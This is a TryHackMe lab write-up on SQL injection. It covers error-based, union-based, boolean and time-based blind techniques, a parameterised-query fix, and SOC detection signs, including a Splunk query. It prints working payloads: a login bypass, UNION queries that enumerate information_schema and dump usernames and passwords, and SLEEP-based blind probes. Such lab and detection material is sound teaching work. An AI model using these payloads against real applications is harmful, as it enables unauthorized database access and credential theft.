# SQL Injection (full room)

| | |
|---|---|
| **Room** | [SQL Injection](https://tryhackme.com/room/sqlinjectionlm) |
| **Topic** | In-band and blind SQL injection: detect, exploit, remediate |
| **Tools** | Firefox, the room's mock-browser lab (TryHackMe) |
| **Difficulty** | Medium |

> Completed the same week as Advent of Cyber Days 8–10 to go deeper than the AoC login-bypass. Answers, flags and recovered credentials are intentionally left out; the screenshots show only the technique, not the final password.

## 1. Why this room
AoC Day 10 (*Let Myself In*) used SQL injection to **bypass a login** with `' OR 1=1 --`. This room covers the other, more damaging use: using the same class of flaw to **read the database** — and the versions that work even when the application shows you almost nothing back.

## 2. The vulnerability
Applications build SQL queries by inserting user input. When the input is concatenated into the query instead of being bound as a parameter, an attacker can inject SQL that changes what the query does:

```sql
SELECT * FROM articles WHERE id = '1';   -- intended
SELECT * FROM articles WHERE id = '1' UNION SELECT 1,2,3; -- injected
```

## 3. Types covered

### In-band SQLi (results come back on the page)

**Error-based** — break the query with a `'` to trigger a database error that leaks structure, then fix it:

```
id=1'                          -> SQL error confirms injectable
id=1 UNION SELECT 1            -> cardinality error (wrong column count)
id=1 UNION SELECT 1,2,3        -> works -> 3 columns
```

![UNION with wrong column count returns a cardinality error](screenshots/01-union-column-error.png)

![Matching the column count (1,2,3) makes the UNION succeed](screenshots/02-three-columns-returned.png)

**Union-based** — once the column count is known, replace a column with data from the database. Setting the original id to a non-existent value (e.g. `0`) hides the real row so only the injected result shows:

```
0 UNION SELECT 1,2,database()
0 UNION SELECT 1,2,group_concat(table_name)  FROM information_schema.tables  WHERE table_schema='<db>'
0 UNION SELECT 1,2,group_concat(column_name) FROM information_schema.columns WHERE table_name='<table>'
0 UNION SELECT 1,2,group_concat(username,':',password SEPARATOR '<br>') FROM <table>
```

`information_schema` is the database's own catalogue of every table and column, which is what makes blind enumeration possible.

### Blind SQLi (little or no output)

- **Authentication bypass** — the app only needs the query to return *true*. `' OR 1=1 --` in the password field satisfies "is there a matching user?" without valid credentials.
- **Boolean-based** — the page shows only two states (e.g. `{"taken":true}` / `false`). Using `LIKE 's%'`, `'sa%'`, `'sb%'` … the attacker confirms the database/table/column/value **one character at a time** by whether the response flips to true.
- **Time-based** — the page returns nothing at all, so timing is the signal. `SLEEP(5)` only runs when the injected condition is true:
  ```
  ' UNION SELECT SLEEP(5),2 WHERE database() LIKE 's%'-- 
  ```
  A ~5-second delay means *true*; an instant response means *false*. The whole database can be read this way, slowly.

## 4. The fix
**Parameterised queries (prepared statements).** Input is bound as data and never interpreted as SQL:

```python
# Vulnerable
query = "SELECT * FROM users WHERE username = '" + u + "' AND password = '" + p + "'"

# Secure
cursor.execute("SELECT * FROM users WHERE username = %s AND password = %s", (u, p))
```

Defence in depth: input validation, least-privilege DB accounts, a WAF, and never returning raw SQL errors to users.

## 5. SOC detection

| Variant | What appears in logs |
|---|---|
| Error-based | repeated `500`s after parameters containing `'` |
| Union-based | `UNION SELECT`, `information_schema`, `group_concat`, `database()`; success = `200` + large response |
| Boolean blind | **hundreds/thousands** of near-identical requests with `LIKE` and a changing character — automation (sqlmap) |
| Time-based | `SLEEP`, `BENCHMARK`, `WAITFOR DELAY`; abnormally high, repeated response times from one IP |

```spl
index=web (uri="*UNION*" OR uri="*information_schema*" OR uri="*SLEEP*" OR uri="*1=1*")
| stats count avg(response_time) as avg_time by src_ip
| where count > 20 OR avg_time > 3
```

- **OWASP:** A03:2021 – Injection · **MITRE ATT&CK:** T1190 – Exploit Public-Facing Application.

## 6. Key takeaways
1. Login bypass is only one use of SQLi; **data extraction** is the bigger risk.
2. Even with no visible output, **boolean and time-based** blind injection read the whole database.
3. The volume and shape of requests is the SOC's main signal: blind SQLi is loud in the logs even when it is silent on screen.
4. The fix is always **parameterised queries** — filtering quotes is not enough.
